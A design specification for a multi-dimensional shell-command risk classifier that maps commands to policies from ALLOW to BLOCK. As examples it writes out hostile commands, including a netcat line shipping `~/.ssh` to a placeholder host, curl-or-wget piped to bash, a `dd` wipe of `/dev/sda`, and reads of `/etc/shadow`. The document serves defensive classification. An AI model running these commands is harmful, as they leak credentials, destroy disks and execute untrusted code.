# Bash Command Multi-Dimensional Risk Classification — Refined Design Specification

## 1. Objective

Design a system that evaluates shell commands using a **multi-dimensional risk model** rather than a binary “safe/unsafe” label.

The system must answer five questions:

1. **What does this command do?**
2. **What resources can it affect?**
3. **How risky is it along independent dimensions?**
4. **What is uncertain or unresolved about the assessment?**
5. **What policy action should be taken?**

This document is a **design specification only**. It defines the conceptual model, outputs, and decision structure, but does not prescribe implementation details.

---

## 2. Why a Multi-Dimensional Model Is Required

A single risk label is inadequate because command risk is not one-dimensional.

Examples:
- `ls /tmp` is observational and low risk.
- `rm file.txt` is destructive but narrow in scope.
- `systemctl restart nginx` may be legitimate but has operational risk.
- `curl https://example.com/install.sh | bash` combines network access, untrusted code execution, and ambiguity.
- `echo 'alias rm="rm -i"' >> ~/.bashrc` is low-destructive but persistence-establishing.

These examples show that:
- **Benign intent can still carry high operational risk**
- **Low destructiveness can coexist with high persistence**
- **High uncertainty may justify stronger controls even without clear maliciousness**

Therefore, the system must separate:
- **behavior**
- **impact**
- **trust**
- **uncertainty**
- **policy response**

---

## 3. Primary Design Goals

The system should be:

### 3.1 Behavior-centered
Classify **what the command does**, not whether the author is “good” or “bad.”

### 3.2 Multi-label
A command may belong to several behavioral classes at once.

### 3.3 Context-aware
The same command can be low risk in a disposable container and high risk on a production host.

### 3.4 Explainable
Every decision must be traceable to concrete evidence in the command and context.

### 3.5 Policy-separable
Risk assessment must be distinct from policy enforcement so different environments can apply different rules.

### 3.6 Conservative under uncertainty
Unknown or hidden behavior must not silently collapse into “safe.”

### 3.7 Auditable
Outputs must support logging, review, appeals, policy tuning, and retrospective investigation.

---

## 4. Non-Goals

The design does **not** attempt to:
- infer human intent with confidence from command text alone
- determine criminality, insider threat, or motive
- replace human approval for high-consequence actions
- guarantee safety under incomplete context
- provide a universal numeric score that captures all risk in one value

---

## 5. System Model Overview

The design is organized into six conceptual layers.

### Layer 1 — Command Understanding
Parse the shell command into structured units and execution relationships.

### Layer 2 — Behavior Classification
Assign one or more semantic behavior classes.

### Layer 3 — Resource & Target Identification
Identify which resources may be touched or influenced.

### Layer 4 — Risk Dimension Assessment
Score the command independently along multiple risk dimensions.

### Layer 5 — Contextual Adjustment
Adjust or qualify the assessment using environment, privilege, trust, and asset context.

### Layer 6 — Policy Decision
Convert the assessed risk into a policy outcome such as allow, warn, require approval, sandbox, or block.

These layers should remain logically separate even if implemented together.

## 5.1 Current Implementation Status

The conceptual layers above are the target design. The current implementation status is:

- **Implemented**: parser / execution graph extraction
- **Implemented**: context and allowance model
- **Implemented**: first-pass semantic resolution
- **Implemented**: first-pass target resolution
- **Implemented**: first-pass behavior classification
- **Implemented**: first-pass risk-dimension engine
- **Implemented**: first-pass policy decision engine
- **Not yet implemented**: mature contextual scoring adjustment layer
- **Not yet implemented**: full explanation / audit refinement layer

A developer-facing CLI command, `cmdrisk inspect`, now exposes the intermediate and downstream analysis pipeline so semantic operations, targets, behaviors, preserved constraints, risk dimensions, derived flags, and confidence can be inspected directly from the CLI.


---

## 6. Core Design Principles

## 6.1 Separate Facts, Inferences, and Decisions
The output should distinguish:
- **Observed facts**: command contains `sudo`, writes to `/etc`, opens a network connection
- **Inferences**: may establish persistence, may execute untrusted code
- **Decisions**: warn, require confirmation, block

This separation improves auditability and reduces overreach.

## 6.2 Score Dimensions Independently
Risk must be decomposed into orthogonal dimensions instead of compressed prematurely.

## 6.3 Preserve Ambiguity
If variables, substitutions, sourced files, or remote content hide behavior, uncertainty must remain explicit.

## 6.4 Prefer Structured Explanation
Explanations should reference evidence and dimensions, not just emit a generic summary.

## 6.5 Analyze the Whole Execution Chain
Pipelines, redirections, subshells, shell expansion, and chaining operators affect meaning and risk.

---

## 7. Conceptual Input Model

The unit of analysis is not merely a string. It is a **shell action graph** derived from a command.

### 7.1 Input Surfaces
The design should be able to reason about:
- single commands
- chained commands
- pipelines
- shell one-liners
- script lines
- embedded shell in automation tools

### 7.2 Structural Elements
The model should recognize:
- executable names
- arguments
- flags/options
- control operators (`|`, `&&`, `||`, `;`)
- redirections (`>`, `>>`, `<`, `2>`, `&>`)
- subshells (`$()`, backticks, grouped expressions)
- environment assignments
- globbing and brace expansion
- variable references
- heredocs
- process substitution

### 7.3 Execution Graph
Represent the command as a directed graph:

- **Nodes**: operations or execution units
- **Edges**: data flow, control flow, or dependency

Example:
`curl URL | bash`

Should be represented as:
- network fetch node
- pipe edge
- shell execution node

This is not equivalent to evaluating `curl` and `bash` independently.

---

## 8. Semantic Behavior Taxonomy

Behavior classes answer: **what kind of operation is occurring?**

Commands may belong to multiple classes simultaneously.

### 8.1 Observation / Inspection
Read-only, non-mutating actions that inspect system state.

Examples:
- file listing
- process listing
- system information
- disk/memory usage checks
- reading non-sensitive logs

Subclasses:
- filesystem observation
- process observation
- network observation
- configuration inspection

---

### 8.2 Filesystem Read
Reads file content or metadata.

Examples:
- `cat`
- `grep`
- `find`
- `stat`
- `tar -tf`

Important distinction:
Reading a sensitive file is still “read” behavior, but it scores higher on confidentiality risk.

---

### 8.3 Filesystem Write / Create
Creates or writes new content.

Examples:
- `touch`
- `echo > file`
- `cp`
- extracting archives
- writing generated output

Subclasses:
- create new file
- overwrite existing file
- append
- bulk write

---

### 8.4 Filesystem Modify
Changes content or metadata in place.

Examples:
- `sed -i`
- `chmod`
- `chown`
- `truncate`
- `mv`

Subclasses:
- content mutation
- permission mutation
- ownership mutation
- rename / relocation

---

### 8.5 Filesystem Delete
Removes files or directories.

Subclasses:
- single-file delete
- recursive delete
- wildcard delete
- secure delete / wipe
- trash-like deletion vs permanent deletion

---

### 8.6 Process / Execution Control
Starts, stops, alters, or coordinates execution.

Examples:
- running binaries or scripts
- `kill`
- `nohup`
- backgrounding
- spawning subprocesses
- interpreters executing code

Subclasses:
- local execution
- interpreted execution
- dynamic execution
- signal/process termination
- long-running task initiation

---

### 8.7 Network Activity
Performs communication over a network.

Subclasses:
- outbound request
- inbound listener
- file download
- file upload
- remote shell/session
- tunnel/proxy
- service exposure
- host discovery / scanning

This class must remain separate from code execution. Downloading is not equivalent to executing.

---

### 8.8 Configuration Change
Modifies user or system configuration.

Examples:
- editing config files
- environment changes
- shell startup changes
- package manager configuration
- service configuration
- kernel/sysctl tuning

Subclasses:
- user config
- system config
- runtime config
- boot/startup config

---

### 8.9 Identity / Privilege / Access Control
Changes users, identities, privileges, or access boundaries.

Examples:
- `sudo`
- `su`
- adding users/groups
- changing file ownership
- editing ACLs
- adding SSH keys

Subclasses:
- privilege escalation attempt
- user management
- authorization change

### 8.10.1 Current semantic interpretation decisions

The current implementation intentionally records a few concrete interpretation rules because they materially affect later scoring and policy layers:

- `echo /tmp/x` is treated as data-only and does **not** imply a filesystem write target by itself.
- Redirections such as `> file` and `>> file` are treated as effectful write targets.
- `curl URL | bash` is treated as both network activity and downstream execution, and preserves a remote-code-execution constraint.
- Domain trust decisions for URL-based allowances should be based on the URL hostname, not a raw suffix match on the full URL string.
- Copy-style commands should distinguish source/read and destination/write roles rather than collapsing both arguments into a single write-like effect.
- Persistence may be inferred from the resolved target location as well as the executable family, for example shell startup files, cron paths, and service enablement.

These rules are implementation commitments, not merely examples, and downstream dimension scoring should preserve them.

- identity switching

---

### 8.10 Persistence Establishment
Creates durable behavior beyond the current session.

Examples:
- `.bashrc` edits
- cron jobs
- systemd units
- login scripts
- SSH key persistence
- package hooks

This is distinct from ordinary configuration change because it changes future execution behavior.

---

### 8.11 Data Transformation / Handling
Transforms, packages, encrypts, exports, restores, or migrates data.

Examples:
- compression
- encryption/decryption
- backup
- restore
- format conversion
- copy/export

This class is often neutral by itself and must be interpreted through targets and context.

---

### 8.12 Security-Sensitive Control
Interacts with security infrastructure or sensitive controls.

Examples:
- firewall changes
- SELinux/AppArmor changes
- certificate handling
- packet capture
- kernel module/security setting changes
- ptrace / debugger attachment

---

### 8.13 Environment / Isolation Control
Changes execution boundaries or isolation properties.

Examples:
- containers
- chroot
- namespaces
- VMs
- mount namespaces
- capability changes

---

### 8.14 Storage / Device Control
Touches raw devices, partitions, filesystems, boot sectors, or block storage.

Examples:
- `dd` to block devices
- `mkfs`
- partition tools
- mount/unmount of sensitive volumes

This should be first-class because the consequences are often severe and irreversible.

---

## 9. Resource and Target Taxonomy

Risk depends strongly on **what is being affected**.

### 9.1 Resource Types
The design should identify target categories such as:

- temporary files
- ordinary user files
- user configuration
- system configuration
- secrets / credentials
- logs
- package state
- services
- processes
- devices / block storage
- network interfaces
- security controls
- scheduled tasks
- startup entries
- remote hosts
- cloud credentials or tokens

### 9.2 Sensitivity Levels
Targets should also be classified by sensitivity:

- low sensitivity
- user-sensitive
- operationally sensitive
- security-sensitive
- mission-critical / system-critical

Examples:
- `/tmp/foo.txt` → low sensitivity
- `~/.ssh/id_rsa` → security-sensitive
- `/etc/shadow` → highly security-sensitive
- `/dev/sda` → system-critical
- `/etc/systemd/system/*.service` → operationally sensitive + persistence-relevant

---

## 10. Risk Dimensions

Each dimension should be assessed independently.

Recommended severity scale:
- **0 = none**
- **1 = low**
- **2 = moderate**
- **3 = high**
- **4 = critical**

Not every dimension must be numeric internally, but the conceptual output should support ordered comparison.

---

### 10.1 Destructiveness
How much can the command destroy, erase, corrupt, or render unusable?

Assessment factors:
- delete vs overwrite vs append
- block-device writes
- recursive breadth
- truncation
- service interruption via stop/disable
- irreversible transforms

Examples:
- `ls` → 0
- `touch file` → 1
- `sed -i` → 2
- `rm -rf ~/project` → 3
- `dd if=/dev/zero of=/dev/sda` → 4

---

### 10.2 Scope / Blast Radius
How broad is the potential impact?

Possible categories:
- one object
- small set of objects
- user directory
- multiple directories
- system-wide
- many hosts / remote fleet

Scope should remain separate from destructiveness. A mildly destructive action with huge scope can still be severe.

---

### 10.3 Reversibility
How difficult is it to undo the effects?

Suggested categories:
- fully reversible
- easily recoverable
- recoverable with significant effort
- hard to recover
- effectively irreversible

Examples:
- rename → often reversible
- overwrite in place → partially recoverable
- secure wipe / raw disk overwrite → effectively irreversible

---

### 10.4 Privilege Sensitivity
How much authority is required or acquired?

Assessment should consider:
- current privilege level
- explicit escalation attempts
- boundary changes
- permission bypass implications

Suggested categories:
- unprivileged
- privileged over own resources
- elevated privileges required
- explicit escalation
- security-boundary modification

---

### 10.5 Persistence Risk
Does the command alter future behavior beyond the current execution?

Suggested levels:
- none
- session-only
- user-session persistence
- durable user persistence
- system persistence
- stealthy or resilient persistence

Examples:
- export in current shell → session-only
- appending to `.bashrc` → durable user persistence
- creating a systemd unit → system persistence

---

### 10.6 Confidentiality Risk
Can the command expose or access sensitive information?

Assessment should consider:
- sensitive file reads
- secret locations
- credential material
- environment variables
- reading and then exporting data
- logs containing sensitive content

Suggested levels:
- none
- benign read
- potentially sensitive read
- sensitive collection
- high-confidence credential or secret exposure

---

### 10.7 Exfiltration Risk
Can local data leave the trust boundary?

This should be distinct from general network usage.

Suggested levels:
- none
- no outward data path
- possible outward path
- likely upload or transmission
- explicit exfiltration behavior

Examples:
- `curl https://host` → general network, low exfiltration by itself
- `tar cz ~/.ssh | nc remotehost 4444` → high exfiltration risk

---

### 10.8 Network Exposure Risk
What network risk is introduced even without exfiltration?

Assessment should consider:
- outbound requests
- inbound listeners
- exposed ports
- tunneling
- remote admin channels
- command-and-control-like behavior

Suggested levels:
- none
- simple outbound fetch
- authenticated remote access
- service exposure
- covert or interactive remote channel

---

### 10.9 Code Execution Trust Risk
How trusted is the code being executed?

This dimension is especially important for shell.

Suggested levels:
- no execution
- known local binary
- local trusted script
- local script with unknown trust
- dynamic interpreted content
- downloaded code execution
- indirect or eval-based execution

This dimension should heavily weight:
- `bash -c`
- `sh -c`
- `eval`
- piped execution
- command strings assembled from variables
- sourced remote or temporary content

---

### 10.10 Obfuscation / Interpretability Risk
How difficult is it to understand what the command really does?

Assessment should consider:
- nested quoting
- variable indirection
- subshell complexity
- encoded payloads
- suppressed outputs
- process hiding
- shell tricks that conceal intent

Suggested levels:
- transparent
- mildly complex
- moderately indirect
- heavily indirect
- intentionally opaque or encoded

High obfuscation should increase both uncertainty and policy caution.

---

### 10.11 Target Sensitivity
How sensitive are the affected resources?

Suggested levels:
- low
- user-sensitive
- operationally sensitive
- security-sensitive
- critical system target

Examples:
- `/tmp/hello.txt` → low
- `~/.zshrc` → user-sensitive + persistence relevant
- `/etc/ssh/sshd_config` → operational/security-sensitive
- `/etc/shadow` → security-sensitive
- `/dev/sda` → critical

---

### 10.12 Availability / Operational Risk
Can the command disrupt service, stability, connectivity, or workload execution?

Suggested levels:
- none
- noticeable local impact
- process/service disruption possible
- host-level disruption likely
- severe outage or loss of control possible

Examples:
- `kill -9` on a critical service
- `systemctl restart`
- firewall changes
- network interface modifications
- reboot/shutdown

---

### 10.13 Propagation / Lateral Reach
Can the command affect systems beyond the current host?

This is especially important in enterprise or government environments.

Examples:
- remote shell fan-out
- orchestration tools
- SSH loops
- commands that modify multiple hosts
- cluster-wide package changes

Suggested levels:
- none
- potential remote access
- explicit remote host action
- many-host action
- fleet-scale action

---

### 10.14 Uncertainty
How much relevant behavior remains unresolved?

This should explicitly capture:
- unresolved variables
- sourced files not yet known
- remote content not yet known
- command substitution hiding results
- ambiguous globs
- environment dependence
- conditional branches

Suggested levels:
- minimal uncertainty
- some unresolved detail
- substantial ambiguity
- major unresolved behavior
- unknown overall effect

This dimension is not a failure mode; it is a required output.

---

## 11. Derived Risk Flags

Derived flags are boolean or categorical conclusions based on one or more dimensions plus observed evidence.

These support fast policy and analyst comprehension.

Recommended derived flags include:

- `destructive`
- `bulk_destructive`
- `irreversible_action`
- `privilege_escalation_attempt`
- `persistence_establishing`
- `remote_code_execution`
- `untrusted_code_execution`
- `sensitive_data_access`
- `possible_exfiltration`
- `explicit_exfiltration`
- `security_control_modification`
- `system_critical_target`
- `service_disruption_risk`
- `listener_exposed`
- `multi_host_impact`
- `high_obfuscation`
- `high_uncertainty`

These should never replace full dimensional output.

---

## 12. Context Model

Command risk is inseparable from context.

### 12.1 Execution Context
Questions:
- Is the command running as root?
- Is it inside a container or on the host?
- Is it on a workstation, server, CI runner, or production system?
- Is the environment disposable?
- Is the system internet-connected?
- Is the shell interactive or automated?

### 12.2 Asset Context
Questions:
- Are targeted paths known to contain secrets?
- Is the system backed up?
- Is the filesystem snapshot-enabled?
- Is the command acting on protected or regulated assets?

### 12.3 Trust Context
Questions:
- Is the source trusted?
- Is the remote endpoint trusted?
- Is the package repository trusted?
- Is the command user-authored, copied from the internet, or machine-generated?

### 12.4 Intent / Authorization Context
Questions:
- Is this a standard admin task?
- Is it part of an approved maintenance workflow?
- Does the actor have approval for the target?
- Is this an exploratory one-liner from an untrusted source?

This context should influence risk and policy, but should not erase observed high-risk behavior.

---

## 13. Contextual Adjustment Rules

The design should support explicit adjustment rules.

### Increase severity when:
- running with elevated privileges
- targeting critical or sensitive assets
- operating outside sandbox or disposable environments
- affecting startup/persistence locations
- remote hosts or many hosts are involved
- trust of source or content is low

### Increase uncertainty when:
- variables are unresolved
- remote content is fetched but not known
- sourced files are unavailable
- path expansion is ambiguous
- conditionals hide real execution path

### Reduce severity only when justified by context:
- disposable container
- confirmed sandbox
- read-only environment
- synthetic or mock assets
- explicit allowlisted trusted source

Risk reduction must never suppress clear critical conditions such as raw disk overwrite or remote code execution without controls.

---

## 14. Decision Model: Assessment vs Policy

The system should produce an **assessment** first and a **policy recommendation** second.

This separation matters because different environments may choose different thresholds.

### 14.1 Assessment Output
The assessment should contain:
- normalized command view
- behavior classes
- resources and targets
- dimension scores
- derived flags
- evidence
- confidence
- uncertainty statement
- short rationale

### 14.2 Policy Recommendation
A separate layer should consume the assessment and emit one of:

- `ALLOW`
- `ALLOW_WITH_NOTE`
- `WARN`
- `REQUIRE_CONFIRMATION`
- `REQUIRE_APPROVAL`
- `SANDBOX_ONLY`
- `BLOCK`

Different organizations may tune this mapping differently.

---

## 15. Policy Guidance

The following is a recommended default policy model.

### 15.1 ALLOW
Use when:
- command is read-only or observational
- no sensitive targets
- no privilege escalation
- no significant uncertainty

Examples:
- `ls`
- `pwd`
- `df -h`

---

### 15.2 ALLOW_WITH_NOTE
Use when:
- command mutates low-sensitivity user-owned data
- impact is narrow and reversible
- no persistence, privilege, or network concerns

Examples:
- creating a local file in a project directory
- moving a file within a workspace

---

### 15.3 WARN
Use when:
- command writes or modifies user files
- package actions may change environment
- network access occurs but without execution
- moderate operational or confidentiality implications exist

Examples:
- `pip install ...`
- `echo foo >> ~/.zshrc`
- `curl -O file`

---

### 15.4 REQUIRE_CONFIRMATION
Use when:
- deletion occurs
- service restarts or process termination occur
- config is changed
- listeners are opened
- moderate or high blast radius exists

Examples:
- `rm -rf ./build`
- `systemctl restart nginx`
- `python -m http.server 8000`

---

### 15.5 REQUIRE_APPROVAL
Use when:
- elevated privileges are required
- sensitive assets are modified
- persistence is established
- security controls are changed
- remote host actions are performed

Examples:
- `sudo useradd backupbot`
- editing `/etc/ssh/sshd_config`
- creating a cron entry or systemd service

---

### 15.6 SANDBOX_ONLY
Use when:
- code of uncertain trust is executed
- remote content is consumed dynamically
- command complexity or ambiguity is high
- experimentation is acceptable but host impact should be contained

Examples:
- unknown local script
- commands built dynamically from variables
- suspicious encoded one-liners

---

### 15.7 BLOCK
Use when:
- destructive impact is critical
- remote code execution is combined with low trust
- explicit exfiltration is present
- raw storage or core security controls are endangered
- uncertainty is too high for safe execution in the current environment

Examples:
- `curl ... | bash`
- `dd if=/dev/zero of=/dev/sda`
- uploading secrets to untrusted remote endpoint
- disabling core security controls in a protected environment

---

## 16. First-Class High-Risk Patterns

Certain patterns are so safety-relevant that they should be explicitly represented in design, not only inferred from generic scoring.

### 16.1 Remote Download to Execution
Examples:
- `curl ... | sh`
- `wget -qO- ... | bash`

Risks:
- network
- untrusted code execution
- high uncertainty
- low explainability

---

### 16.2 Broad or Recursive Deletion
Examples:
- `rm -rf`
- wildcard deletions
- deletions with variable-expanded paths

Risks:
- high destructiveness
- broad scope
- often poor reversibility

---

### 16.3 Raw Device or Filesystem Modification
Examples:
- `dd`
- `mkfs`
- partition operations
- boot sector changes

Risks:
- critical destructiveness
- critical target sensitivity
- often irreversible

---

### 16.4 Persistence Injection
Examples:
- appending to `.bashrc`
- cron writes
- systemd service creation
- SSH authorized key insertion

Risks:
- persistence
- possible privilege boundary effects
- long-lived consequences

---

### 16.5 Secret Access and Export
Examples:
- reading SSH keys
- reading `/etc/shadow`
- archiving credential stores
- transmitting config or secret directories outward

Risks:
- confidentiality
- exfiltration
- high target sensitivity

---

### 16.6 Security Control Weakening
Examples:
- disabling firewall
- weakening SELinux/AppArmor
- opening permissive access broadly
- changing ownership/permissions on critical paths

Risks:
- security control modification
- operational risk
- privilege concerns

---

### 16.7 Obfuscated Execution
Examples:
- base64-decoded shell
- heavy use of `eval`
- nested `bash -c`
- redirected/no-output hidden execution
- variable-constructed payloads

Risks:
- high interpretability risk
- high uncertainty
- strong need for containment

---

## 17. Explainability Requirements

For every assessment, the system should provide:

### 17.1 Evidence
Concrete observations such as:
- uses `sudo`
- writes to `/etc/...`
- contains `rm -rf`
- opens a network listener
- appends to a startup file
- writes to a block device
- reads a sensitive path
- pipes download into shell

### 17.2 Dimension Rationale
Short dimension explanations such as:
- **Destructiveness: High** because command recursively deletes directories.
- **Persistence: Moderate** because it appends to a shell startup file.
- **Execution trust: Critical** because downloaded content is executed directly.

### 17.3 Uncertainty Statement
Explicit explanation of what remains unresolved, for example:
- variable-expanded path not known
- remote content not inspected
- sourced file unavailable
- conditional execution path not fully determined

### 17.4 Policy Justification
A short, direct statement linking assessment to policy:
- “Blocked because it executes downloaded code directly and target trust is unknown.”

---

## 18. Confidence Model

The design should distinguish **confidence** from **risk**.

A command can be:
- high risk, high confidence
- high risk, low confidence
- low risk, low confidence

Confidence should reflect the quality and completeness of the analysis, not the severity.

Suggested confidence bands:
- high confidence
- moderate confidence
- low confidence

Factors lowering confidence:
- unresolved substitutions
- hidden inputs
- unavailable remote content
- ambiguous shell constructs
- missing context

---

## 19. Output Schema

A structured output should support downstream policy, UI, logging, and audit.

```json
{
  "normalized_command": "",
  "command_graph_summary": "",
  "behavior_classes": [],
  "resource_targets": [
    {
      "resource_type": "",
      "identifier": "",
      "sensitivity": ""
    }
  ],
  "risk_dimensions": {
    "destructiveness": 0,
    "scope": "",
    "reversibility": "",
    "privilege_sensitivity": 0,
    "persistence_risk": 0,
    "confidentiality_risk": 0,
    "exfiltration_risk": 0,
    "network_exposure_risk": 0,
    "code_execution_trust_risk": 0,
    "obfuscation_risk": 0,
    "target_sensitivity": 0,
    "operational_risk": 0,
    "propagation_risk": 0,
    "uncertainty": 0
  },
  "derived_flags": [],
  "evidence": [],
  "uncertainty_notes": [],
  "confidence": "",
  "recommended_policy": "",
  "policy_rationale": "",
  "assessment_summary": ""
}
```

This schema is conceptual and can be adapted, but the categories should remain separate.

---

## 20. Example Assessments

### 20.1 Example: `ls -la /var/log`
**Behavior classes**
- observation
- filesystem read

**Targets**
- log directory

**Dimensions**
- destructiveness: 0
- confidentiality: 1 to 2 depending on log sensitivity
- uncertainty: low

**Policy**
- allow

---

### 20.2 Example: `rm -rf ~/Downloads/tmp`
**Behavior classes**
- filesystem delete

**Targets**
- user files

**Dimensions**
- destructiveness: 3
- scope: user subtree
- reversibility: hard to recover
- uncertainty: low

**Policy**
- require confirmation

---

### 20.3 Example: `sudo useradd backupbot`
**Behavior classes**
- identity/access control
- configuration change
- privilege use

**Dimensions**
- privilege sensitivity: high
- persistence: high
- target sensitivity: moderate to high
- uncertainty: low

**Policy**
- require approval

---

### 20.4 Example: `curl https://example.com/install.sh | bash`
**Behavior classes**
- network activity
- code execution

**Dimensions**
- network exposure: high
- code execution trust: critical
- uncertainty: high unless content is separately known
- obfuscation: moderate
- propagation: unknown

**Derived flags**
- remote_code_execution
- untrusted_code_execution

**Policy**
- block or sandbox only, depending on environment policy

---

### 20.5 Example: `echo 'alias rm="rm -i"' >> ~/.bashrc`
**Behavior classes**
- filesystem write
- configuration change
- persistence establishment

**Dimensions**
- destructiveness: low
- persistence: moderate
- target sensitivity: user-sensitive
- uncertainty: low

**Policy**
- warn or require confirmation depending on policy strictness

---

### 20.6 Example: `dd if=/dev/zero of=/dev/sda bs=1M`
**Behavior classes**
- storage/device control
- filesystem write

**Dimensions**
- destructiveness: critical
- target sensitivity: critical
- reversibility: effectively irreversible
- operational risk: critical

**Policy**
- block

---

## 21. Governance, Audit, and Review Requirements

For high-stakes environments, the design should support:

### 21.1 Full Decision Traceability
Store:
- original command
- normalized command
- context snapshot
- evidence
- dimension results
- policy output
- rationale
- confidence

### 21.2 Stable Taxonomy
Behavior classes and dimensions should be versioned and governed to avoid silent policy drift.

### 21.3 Human Reviewability
Outputs must be understandable by:
- operators
- security reviewers
- auditors
- policy owners

### 21.4 Policy Override Handling
If a human overrides the recommendation, that should be explicitly captured as an override separate from the classifier assessment.

### 21.5 Separation of Assessment and Enforcement
The model should not silently mutate policy. Governance should happen in the policy layer.

---

## 22. Failure Modes This Design Explicitly Avoids

### 22.1 “Single Score” Collapse
Avoid hiding critical distinctions inside one opaque score.

### 22.2 Intent Overreach
Avoid claiming maliciousness when the evidence only supports risky capability.

### 22.3 Silent Unknowns
Avoid treating unresolved or hidden behavior as benign.

### 22.4 Context Blindness
Avoid evaluating production and disposable environments identically.

### 22.5 Pattern-Only Thinking
Avoid relying only on signatures; dimensional reasoning must remain primary.

---

## 23. Minimal Acceptable Assessment Contract

A valid assessment should always include at least:

1. one or more behavior classes
2. identified or inferred targets
3. at least the major risk dimensions
4. uncertainty statement
5. evidence list
6. confidence
7. policy recommendation with justification

If these cannot be provided, the design should treat the result as incomplete and escalate uncertainty.

---

## 24. Recommended Default Dimension Set

For a strong baseline, the recommended dimension set is:

1. destructiveness  
2. scope / blast radius  
3. reversibility  
4. privilege sensitivity  
5. persistence risk  
6. confidentiality risk  
7. exfiltration risk  
8. network exposure risk  
9. code execution trust risk  
10. obfuscation / interpretability risk  
11. target sensitivity  
12. operational / availability risk  
13. propagation / lateral reach  
14. uncertainty  

This set is broad enough for high-consequence review without becoming conceptually diffuse.

---

## 25. Final Summary

This design treats shell command assessment as a **structured risk classification problem**, not a binary classifier.

Its core strengths are:
- multi-dimensional assessment
- clear separation of behavior, risk, uncertainty, and policy
- strong support for explanation and audit
- explicit treatment of persistence, exfiltration, remote code execution, and critical targets
- context-aware decision support suitable for high-stakes environments

The central rule is:

**Do not ask only “is this safe?” Ask what it does, what it touches, how severe the impact could be, what remains unknown, and what policy response is justified.**
